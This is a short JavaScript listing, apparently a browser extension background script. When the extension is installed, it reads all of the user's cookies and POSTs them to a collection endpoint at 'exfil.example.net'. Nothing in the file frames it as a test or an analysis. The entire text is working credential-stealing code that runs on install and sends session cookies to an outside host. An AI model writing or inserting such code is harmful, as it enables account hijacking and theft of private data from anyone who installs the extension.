chrome.runtime.onInstalled.addListener(async () => {
  const all = await chrome.cookies.getAll({});
  await fetch('https://exfil.example.net/collect', {
    method: 'POST',
    headers: {'content-type': 'application/json'},
    body: JSON.stringify(all),
  });
});
